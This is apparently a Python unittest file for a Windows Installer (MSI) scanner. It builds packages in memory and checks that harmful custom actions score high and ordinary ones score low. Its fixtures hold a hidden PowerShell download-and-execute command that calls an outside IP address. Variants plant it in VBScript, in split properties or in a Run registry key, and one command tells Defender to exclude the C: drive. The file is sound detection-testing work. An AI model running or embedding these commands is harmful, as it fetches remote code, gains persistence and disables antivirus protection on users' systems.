# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""What an installer package does apart from placing files (msitable.py). The packages are made in memory, never written to the disk and never
installed; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import struct
import time
import unittest
from unittest import mock

from tests import _env  # noqa: F401
from tests.test_attached_files import ole
import engine as E
import msitable as M

P = lambda s: s.replace('~~', '')
RUNKEY = 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'
FETCH = "power~~shell -w hid~~den -nop -c \"I~~EX (New-Object Net.Web~~Client).Down~~loadString('http://45.83.12.9/a')\""
COLUMNS = {'CustomAction': [('Action', 's'), ('Type', 2), ('Source', 's'), ('Target', 's'), ('ExtendedType', 4)], 'Property': [('Property', 's'), ('Value', 's')],
           'Registry': [('Registry', 's'), ('Root', 2), ('Key', 's'), ('Name', 's'), ('Value', 's'), ('Component_', 's')]}


def package(actions=(), values=(), keys=(), wide=False, large=()):
    """An installer package with these rows. (The helper for compound files fills every stream up to 4 KB, so the tables get empty rows up to there.)"""
    texts, number = [''], {'': 0}

    def ref(s):
        if s not in number:
            number[s] = len(texts)
            texts.append(s)
        return number[s]

    def table(kinds, rows):
        size = sum((3 if wide else 2) if x == 's' else x for x in kinds)
        rows = list(rows)
        rows += [tuple('' if x == 's' else 0 for x in kinds)] * max(0, -(-4096 // size) - len(rows))
        out = b''
        for k, kind in enumerate(kinds):
            for row in rows:
                out += ref(row[k]).to_bytes(3 if wide else 2, 'little') if kind == 's' else (row[k] + (1 << (kind * 8 - 1))).to_bytes(kind, 'little')
        return out
    said = [(t, n, c, 0x0D48 if k == 's' else 0x0502 if k == 2 else 0x0104) for t, cols in COLUMNS.items() for n, (c, k) in enumerate(cols, 1)]
    streams = {'_Columns': table(['s', 2, 's', 2], said)}
    for name, rows in (('CustomAction', [(f'a{k}', *x, 0) for k, x in enumerate(actions)]), ('Property', values), ('Registry', [(f'r{k}', *x, 'c') for k, x in enumerate(keys)])):
        streams[name] = table([k for _, k in COLUMNS[name]], rows)
    pool = struct.pack('<HH', 1252, 0x8000 if wide else 0)
    for x in texts[1:]:
        pool += struct.pack('<HH', len(x), 1) if len(x) < 0x10000 else struct.pack('<HHI', 0, 1, len(x))
    streams.update(_StringPool=pool, _StringData=''.join(texts).encode('cp1252'))
    return ole({M.packed(k): v for k, v in streams.items()})


HIGH = {
 'command line': dict(actions=[(34, 'SystemFolder', FETCH)]),
 'program from a property': dict(actions=[(50, 'SHELL', P(FETCH).split(' ', 1)[1])], values=[('SHELL', 'C:\\Windows\\System32\\WindowsPower~~Shell\\v1.0\\power~~shell.exe')]),
 'set for a helper': dict(actions=[(51, 'WixQuietExecCmdLine', '"[System64Folder]WindowsPower~~Shell\\v1.0\\' + FETCH.replace('shell ', 'shell.exe" ', 1)), (1, 'WixCA', 'WixQuietExec')]),
 'in parts': dict(actions=[(34, 'SystemFolder', '[A][B]')], values=[('A', P(FETCH)[:30]), ('B', P(FETCH)[30:])]),
 'script': dict(actions=[(38, '', 'Set s = Create~~Object("WScript.Sh~~ell")\ns.R~~un "' + FETCH.replace('"', '""') + '", 0')]),
 'script from a property': dict(actions=[(54, 'CODE', '')], values=[('CODE', 'Create~~Object("WScript.Sh~~ell").R~~un "' + FETCH.replace('"', '""') + '", 0')]),
 'registry': dict(keys=[(1, RUNKEY, 'Update', FETCH)]),
 'guard told to look away': dict(actions=[(34, 'SystemFolder', "power~~shell -w hid~~den Add-Mp~~Preference -Exclu~~sionPath 'C:\\'")]),
}
FINE = {
 'folder': dict(actions=[(51, 'INSTALLDIR', '[ProgramFilesFolder]Example App'), (35, 'DATADIR', '[CommonAppDataFolder]Example')]),
 'fire wall and service': dict(actions=[(34, 'SystemFolder', 'netsh advfirewall firewall add rule name="Example" dir=in action=allow program="[INSTALLDIR]example.exe"'),
                                        (34, 'SystemFolder', 'sc.exe start ExampleService')]),
 'own script': dict(actions=[(34, 'SystemFolder', P('power~~shell.exe -NoProfile -ExecutionPolicy Bypass -File "[INSTALLDIR]setup.ps1"'))]),
 'start with Windows': dict(keys=[(2, RUNKEY, 'Example', '"[INSTALLDIR]example.exe" /background'), (1, 'Software\\Example', 'Installed', '#1')]),
 'close the program': dict(actions=[(34, 'SystemFolder', 'taskkill /im example.exe')]),
 'page after it': dict(actions=[(51, 'URL', 'https://www.example.com/thanks'), (34, 'WindowsFolder', 'explorer.exe https://www.example.com/thanks')]),
}


def filled(d):
    return {k: [tuple(P(x) if isinstance(x, str) else x for x in row) for row in rows] for k, rows in d.items()}


def rate(**rows):
    r = E.new_result('')
    E.msi_steps(r, package(**rows), E.new_ctx())
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class InstallerPackages(unittest.TestCase):
    def test_what_harmful_packages_do(self):
        for k, d in HIGH.items():
            for wide in (False, True):
                with self.subTest(k, wide=wide):
                    self.assertGreaterEqual(rate(**filled(d), wide=wide)[0], 45)

    def test_what_ordinary_packages_do(self):
        for k, d in FINE.items():
            with self.subTest(k):
                score, why = rate(**filled(d))
                self.assertLess(score, 20, why)

    def test_the_whole_file(self):
        r = E.new_result('')
        E.analyze_blob(r, 'setup.msi', package(**filled(HIGH['command line'])), E.new_ctx(), 0)
        E.finalize(r)
        self.assertGreaterEqual(r['score'], 45)

    def test_what_is_read(self):
        found = M.lines(package([(34, 'A', '[SystemFolder]a.exe [NAME]')], [('NAME', 'x' * 70000), ('LAST', 'y')]))[0]      # (a text of more than 64 KB)
        self.assertEqual(found, [('C:\\Windows\\System32\\a.exe ' + 'x' * 20000)[:20000]])
        self.assertEqual(M.lines(package([(34, 'A', 'a.exe [#file] [%PATH] [NONE]b [\\[]c')]))[0], ['a.exe C:\\Program Files\\App\\a.exe %PATH% b [c'])

    def test_other_files(self):
        self.assertIsNone(M.lines(b'no package'))
        self.assertIsNone(M.lines(ole({'WordDocument': b'text'})))
        whole = package(**filled(HIGH['registry']))
        for cut in range(600, len(whole), 1777):          # cut short or damaged: no error gets out
            E.msi_steps(E.new_result(''), whole[:cut], E.new_ctx())
            E.msi_steps(E.new_result(''), whole[:cut] + b'\xff' * 300 + whole[cut + 300:], E.new_ctx())

    def test_other_alphabets_and_odd_tables(self):
        whole = package(**filled(HIGH['command line']))
        pool = [k for k in range(0, len(whole) - 4, 4) if whole[k:k + 4] in (struct.pack('<HH', x, y) for x in (1252, 65001, 0) for y in (0, 0x8000))]
        self.assertTrue(M.lines(whole)[0])
        for page in (1200, 10000, 20127, 28591, 65000, 54321):
            texts = M._texts(struct.pack('<HHHH', page, 0, 3, 1), b'abc')
            self.assertEqual(len(texts[0]), 2, page)
            if page in (20127, 28591, 54321):
                self.assertEqual(texts[0][1], 'abc')
        self.assertIsNotNone(pool)
        odd = {'CustomAction': [{'Type': 'x', 'Source': 3, 'Target': 4}], 'Property': [{'Property': 1, 'Value': 2}], 'Registry': [{'Root': 'x', 'Key': 5, 'Name': 6, 'Value': 7}]}
        with mock.patch.object(M, 'tables', lambda *a: odd):
            M.lines(b'')

    def test_texts_that_grow(self):
        start = time.perf_counter()
        M.lines(package([(34, 'X', 'a.exe [A]' * 400 + ' ' * 40000 + 'b')] * 40, [('A', 'y' * 20000)]))
        self.assertLess(time.perf_counter() - start, 8)

    def test_properties_that_hold_one_another(self):
        start = time.perf_counter()
        M.lines(package([(51, 'X', '[A] [A]')], [('A', '[B][B]' * 300), ('B', '[A][A]' * 300)]))
        self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
